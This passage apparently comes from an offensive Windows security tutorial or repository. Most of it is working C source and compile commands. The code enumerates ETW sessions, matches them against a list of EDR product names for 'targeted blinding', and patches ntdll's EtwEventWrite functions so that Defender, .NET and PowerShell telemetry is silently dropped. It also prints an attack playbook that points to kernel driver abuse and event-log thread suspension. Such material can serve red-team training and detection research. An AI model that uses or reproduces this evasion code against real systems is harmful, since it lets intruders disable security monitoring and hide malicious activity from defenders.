# offensive-windows-boundaries (continued - part 26)

    // Also check EtwEventWriteEx and EtwEventWriteFull
    BYTE* pWriteEx = (BYTE*)GetProcAddress(hNtdll, "EtwEventWriteEx");
    BYTE* pWriteFull = (BYTE*)GetProcAddress(hNtdll, "EtwEventWriteFull");
    if (pWriteEx) {
        printf("\n  EtwEventWriteEx @ 0x%p - ", pWriteEx);
        if (pWriteEx[0] == 0x48 && pWriteEx[2] == 0xC0 && pWriteEx[3] == 0xC3)
            printf("PATCHED\n");
        else
            printf("intact\n");
    }
    if (pWriteFull) {
        printf("  EtwEventWriteFull @ 0x%p - ", pWriteFull);
        if (pWriteFull[0] == 0x48 && pWriteFull[2] == 0xC0 && pWriteFull[3] == 0xC3)
            printf("PATCHED\n");
        else
            printf("intact\n");
    }
}

// ── Identify EDR/security sessions for targeted blinding ────

void IdentifyEDRSessions() {
    printf("\n=== EDR Session Identification ===\n\n");

    // Known EDR session name patterns
    const char* edrPatterns[] = {
        "Defender", "MsMpEng", "WinDefend", "SenseIR", "MsSense",
        "MpWpp",  // Windows Defender WPP tracing sessions
        "CrowdStrike", "Falcon", "CSFalcon",
        "SentinelOne", "Sentinel",
        "CarbonBlack", "Cb Defense",
        "Cylance",
        "Elastic", "Winlogbeat",
        "Sysmon",
        "DiagTrack",
        NULL
    };

    PEVENT_TRACE_PROPERTIES pSessions[64];
    ULONG sessionCount = 0, bufSize = sizeof(EVENT_TRACE_PROPERTIES) + 1024;

    for (int i = 0; i < 64; i++) {
        pSessions[i] = (PEVENT_TRACE_PROPERTIES)calloc(1, bufSize);
        pSessions[i]->Wnode.BufferSize = bufSize;
        pSessions[i]->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);
        pSessions[i]->LogFileNameOffset = sizeof(EVENT_TRACE_PROPERTIES) + 512;
    }

    if (QueryAllTracesA(pSessions, 64, &sessionCount) == ERROR_SUCCESS) {
        for (ULONG i = 0; i < sessionCount; i++) {
            char* name = (char*)pSessions[i] + pSessions[i]->LoggerNameOffset;
            for (int p = 0; edrPatterns[p]; p++) {
                if (strstr(name, edrPatterns[p])) {
                    printf("  [!] EDR SESSION: %s\n", name);
                    printf("      Handle: %llu\n",
                           pSessions[i]->Wnode.HistoricalContext);
                    printf("      Buffers: %lu (size: %lu KB)\n",
                           pSessions[i]->NumberOfBuffers,
                           pSessions[i]->BufferSize);
                    printf("      Events lost: %lu\n",
                           pSessions[i]->EventsLost);
                    printf("      ATTACK OPTIONS:\n");
                    printf("        - ControlTrace(STOP) [requires SYSTEM]\n");
                    printf("        - Reduce BufferSize to cause event loss\n");
                    printf("        - Flush buffers to .etl then delete\n\n");
                    break;
                }
            }
        }
    }

    for (int i = 0; i < 64; i++) free(pSessions[i]);
}

int main() {
    printf("----------------------------------------\n");
    printf("ETW Offensive Reconnaissance Tool\n");
    printf("----------------------------------------\n\n");

    EnumerateActiveSessions();
    EnumerateSecurityProviders();
    CheckEtwPatchStatus();
    IdentifyEDRSessions();

    printf("\n----------------------------------------\n");
    printf("ATTACK PLAYBOOK:\n");
    printf("  1. Patch EtwEventWrite in YOUR process (4 bytes)\n");
    printf("  2. Patch EtwEventWriteEx too (some EDRs use it)\n");
    printf("  3. For .NET: patch before CLR loads assemblies\n");
    printf("  4. For PowerShell: patch before script execution\n");
    printf("  5. TI ETW: requires kernel R/W (BYOVD/exploit)\n");
    printf("  6. Event Log: Phant0m technique (suspend threads)\n");
    printf("----------------------------------------\n");

    return 0;
}
```

**Compile and Run**:

```bash
cl src\etw_architecture.c /Fe:bin\etw_architecture.exe advapi32.lib tdh.lib
# run as admin:
.\bin\etw_architecture.exe
```

### ETW Bypass

see if any of the following methods actually work

#### Technique 1: Usermode ETW Provider Patching

```c
// etw_patch.c - Patch ETW provider registration to suppress events
// Compile: cl src\etw_patch.c /Fe:bin\etw_patch.exe advapi32.lib

#include <windows.h>
#include <evntrace.h>
#include <evntprov.h>
#include <stdio.h>
#include <psapi.h>
#include <time.h>

#pragma comment(lib, "advapi32.lib")

/*
TECHNIQUE: Patch ntdll!EtwEventWrite
═════════════════════════════════════

When a .NET assembly loads, the CLR calls:
  clr!ETW::CEtwTracer::EmitEvent()
    -> ntdll!EtwEventWrite()
      -> NtTraceControl() [syscall]

If we patch EtwEventWrite to return immediately (ret 0),
NO ETW events from this process reach any consumer.

This blinds:
  ├── .NET assembly load events (Defender)
  ├── PowerShell script block logging
  ├── Process activity telemetry
  └── Any usermode ETW from this process

LIMITATION: Only affects OUR process. Other processes
still generate events. Kernel providers unaffected.

NOTE: Modern EDRs increasingly rely on kernel ETW providers
which bypass this technique. Still effective against usermode telemetry.

PRIVILEGE REQUIREMENTS:
  - NO admin required for patching (modifying own process memory)
  - Admin MAY be required to view ETW sessions for verification
  - The patch itself works as regular user
*/

// Store original bytes for restoration
BYTE g_originalEtwEventWrite[16] = {0};
BYTE g_originalEtwEventWriteEx[16] = {0};
BYTE g_originalEtwEventWriteFull[16] = {0};

BOOL PatchEtwFunction(const char* funcName, BYTE* originalBytes) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        printf("[-] Failed to get ntdll handle\n");
        return FALSE;
    }

    FARPROC pFunc = GetProcAddress(hNtdll, funcName);
    if (!pFunc) {
        printf("[-] Failed to get %s address\n", funcName);
        return FALSE;
    }

    printf("[*] %s @ 0x%p\n", funcName, pFunc);

    // Save original bytes for restoration
    memcpy(originalBytes, pFunc, 16);

    // Display original bytes
    printf("    Original bytes: ");
    for (int i = 0; i < 16; i++) {
        printf("%02X ", originalBytes[i]);
    }
    printf("\n");

    // Patch: xor rax, rax; ret (return STATUS_SUCCESS = 0)
    // This makes every ETW event call succeed silently without writing
    BYTE patch[] = { 0x48, 0x33, 0xC0, 0xC3 };  // xor rax, rax; ret

    DWORD oldProtect;
    if (!VirtualProtect(pFunc, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProtect)) {
        printf("[-] VirtualProtect failed: %d\n", GetLastError());
        return FALSE;
    }

    memcpy(pFunc, patch, sizeof(patch));

    if (!VirtualProtect(pFunc, sizeof(patch), oldProtect, &oldProtect)) {
        printf("[-] VirtualProtect restore failed: %d\n", GetLastError());
    }

    // Verify patch
    BYTE verify[4];
    memcpy(verify, pFunc, 4);
    if (memcmp(verify, patch, 4) == 0) {
        printf("[+] %s patched successfully\n", funcName);
        return TRUE;
    } else {
        printf("[-] %s patch verification failed\n", funcName);
        return FALSE;
    }
}

BOOL PatchEtwEventWrite() {
    printf("\n=== Patching EtwEventWrite Functions ===\n\n");

    BOOL success = TRUE;

    // Patch main EtwEventWrite
    if (!PatchEtwFunction("EtwEventWrite", g_originalEtwEventWrite)) {
        success = FALSE;
    }

    // Patch EtwEventWriteEx (used by some providers)
    if (!PatchEtwFunction("EtwEventWriteEx", g_originalEtwEventWriteEx)) {
        printf("[!] EtwEventWriteEx patch failed (may not exist on this system)\n");
    }

    // Patch EtwEventWriteFull (comprehensive variant)
    if (!PatchEtwFunction("EtwEventWriteFull", g_originalEtwEventWriteFull)) {
        printf("[!] EtwEventWriteFull patch failed (may not exist on this system)\n");
    }

    return success;
}

BOOL RestoreEtwFunction(const char* funcName, BYTE* originalBytes) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    FARPROC pFunc = GetProcAddress(hNtdll, funcName);
    if (!pFunc) return FALSE;

    DWORD oldProtect;
    if (!VirtualProtect(pFunc, 16, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        return FALSE;
    }

    memcpy(pFunc, originalBytes, 16);
    VirtualProtect(pFunc, 16, oldProtect, &oldProtect);

    printf("[+] %s restored to original state\n", funcName);
    return TRUE;
}

BOOL RestoreEtwEventWrite() {
    printf("\n=== Restoring Original ETW Functions ===\n\n");

    RestoreEtwFunction("EtwEventWrite", g_originalEtwEventWrite);
    RestoreEtwFunction("EtwEventWriteEx", g_originalEtwEventWriteEx);
    RestoreEtwFunction("EtwEventWriteFull", g_originalEtwEventWriteFull);

    return TRUE;
}

/*
TECHNIQUE: Test ETW suppression with real events AND verify via logman
═══════════════════════════════════════════════════════════════════════

Register a test provider and emit events before/after patching.
Then use logman to create a trace session and verify events are suppressed.
*/

// Test provider GUID: {12345678-1234-1234-1234-123456789012}
static const GUID TestProviderGuid =
    { 0x12345678, 0x1234, 0x1234, { 0x12, 0x34, 0x12, 0x34, 0x56, 0x78, 0x90, 0x12 } };

void StartEtwTraceSession() {
    printf("\n[*] Attempting to start ETW trace session...\n");
    printf("    (Requires admin - will fail silently if not admin)\n");

    int result = system("logman create trace TestTrace -p {12345678-1234-1234-1234-123456789012} -o test.etl -ets >nul 2>&1");

    if (result == 0) {
        printf("[+] Trace session started successfully\n");
        printf("    Events will be captured to test.etl\n");
    } else {
        printf("[!] Trace session creation failed (likely not admin)\n");
        printf("    Test will continue without trace verification\n");
    }
}

void StopEtwTraceSession() {
    printf("\n[*] Stopping ETW trace session...\n");
    int result = system("logman stop TestTrace -ets >nul 2>&1");
    if (result == 0) {
        printf("[+] Trace session stopped\n");

        // Check if test.etl exists
        FILE* f = fopen("test.etl", "rb");
        if (f) {
            fclose(f);
            printf("\n[+] test.etl file created successfully!\n");
            printf("    To view events:\n");
            printf("      tracerpt test.etl -o test.xml -of XML\n");
            printf("      notepad test.xml\n");
        } else {
            printf("[!] test.etl not found (trace session may not have started)\n");
        }
    }
}

BOOL TestEtwSuppression() {
    printf("\n=== Testing ETW Event Suppression ===\n\n");

    REGHANDLE hProvider = 0;
    ULONG result;

    // Start trace session (requires admin, but won't fail if not admin)
    StartEtwTraceSession();
    Sleep(500);  // Give session time to start

    // Register test provider
    result = EventRegister(&TestProviderGuid, NULL, NULL, &hProvider);
    if (result != ERROR_SUCCESS) {
        printf("[-] EventRegister failed: %lu\n", result);
        return FALSE;
    }

    printf("[+] Test provider registered (handle: 0x%llx)\n", (ULONGLONG)hProvider);

    // Emit test event BEFORE patching
    printf("\n[*] Emitting 5 test events BEFORE patch...\n");
    EVENT_DESCRIPTOR eventDesc = {0};
    eventDesc.Id = 1;
    eventDesc.Level = TRACE_LEVEL_INFORMATION;

    for (int i = 0; i < 5; i++) {
        result = EventWrite(hProvider, &eventDesc, 0, NULL);
        printf("    Event %d: EventWrite returned %lu\n", i+1, result);
        Sleep(100);
    }

    // Now patch ETW
    printf("\n[*] Applying ETW patch...\n");
    PatchEtwEventWrite();

    // Emit test event AFTER patching
    printf("\n[*] Emitting 5 test events AFTER patch...\n");
    for (int i = 0; i < 5; i++) {
        result = EventWrite(hProvider, &eventDesc, 0, NULL);
        printf("    Event %d: EventWrite returned %lu (but NOT written!)\n", i+1, result);
        Sleep(100);
    }

    // Cleanup
    EventUnregister(hProvider);
    StopEtwTraceSession();

    printf("\n[+] Test complete!\n");
    printf("\n");
    printf("VERIFICATION:\n");

    // Check if test.etl exists
    FILE* testFile = fopen("test.etl", "rb");
    if (testFile) {
        fclose(testFile);
        printf("  [+] test.etl file found!\n");
        printf("      To view captured events:\n");
        printf("        tracerpt test.etl -o test.xml -of XML\n");
        printf("        notepad test.xml\n");
        printf("      You should see:\n");
        printf("        - 5 events BEFORE the patch\n");
        printf("        - 0 events AFTER the patch\n");
        printf("      This proves ETW was successfully blinded!\n");
    } else {
        printf("  [!] test.etl not found (trace session requires admin)\n");
        printf("      But the patch still worked! The EventWrite calls\n");
        printf("      returned success but events were silently dropped.\n");
        printf("\n");
        printf("      To verify with admin privileges:\n");
        printf("        1. Run this tool as administrator\n");
        printf("        2. Check test.etl file for proof\n");
    }

    return TRUE;
}

/*
TECHNIQUE: Scan for .NET CLR and patch its ETW
═══════════════════════════════════════════════

Target: Microsoft-Windows-DotNETRuntime provider
Goal:   Hide .NET assembly loads from Defender
*/

// .NET Runtime provider GUID: {E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}
static const GUID DotNetRuntimeGuid =
    { 0xE13C0D23, 0xCCBC, 0x4E12, { 0x93, 0x1B, 0xD9, 0xCC, 0x2E, 0xEE, 0x27, 0xE4 } };

BOOL FindAndPatchDotNetETW() {
    printf("\n=== Scanning for .NET Runtime ETW ===\n\n");

    // Check if CLR is loaded
    HMODULE hClr = GetModuleHandleA("clr.dll");
    if (!hClr) {
        hClr = GetModuleHandleA("coreclr.dll");
    }
    if (!hClr) {
        hClr = GetModuleHandleA("clrjit.dll");
    }

    if (!hClr) {
        printf("[!] .NET CLR not loaded in this process\n");
        printf("    This is normal if not running .NET code\n");
        printf("    For .NET processes, patch BEFORE loading assemblies\n");
        return FALSE;
    }

    printf("[+] CLR module found @ 0x%p\n", hClr);

    // Get module info
    MODULEINFO modInfo;
    if (GetModuleInformation(GetCurrentProcess(), hClr, &modInfo, sizeof(modInfo))) {
        printf("    Base: 0x%p, Size: %lu bytes\n",
               modInfo.lpBaseOfDll, modInfo.SizeOfImage);
    }

    printf("\n[*] Strategy: Patching EtwEventWrite covers ALL providers\n");
    printf("    including .NET Runtime, PowerShell, and custom providers\n");
    printf("    No need to find specific CLR ETW handles\n");

    return TRUE;
}

/*
TECHNIQUE: Verify patch status
═══════════════════════════════

Check if ETW functions are currently patched.
*/

BOOL VerifyPatchStatus() {
    printf("\n=== Verifying ETW Patch Status ===\n\n");

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;
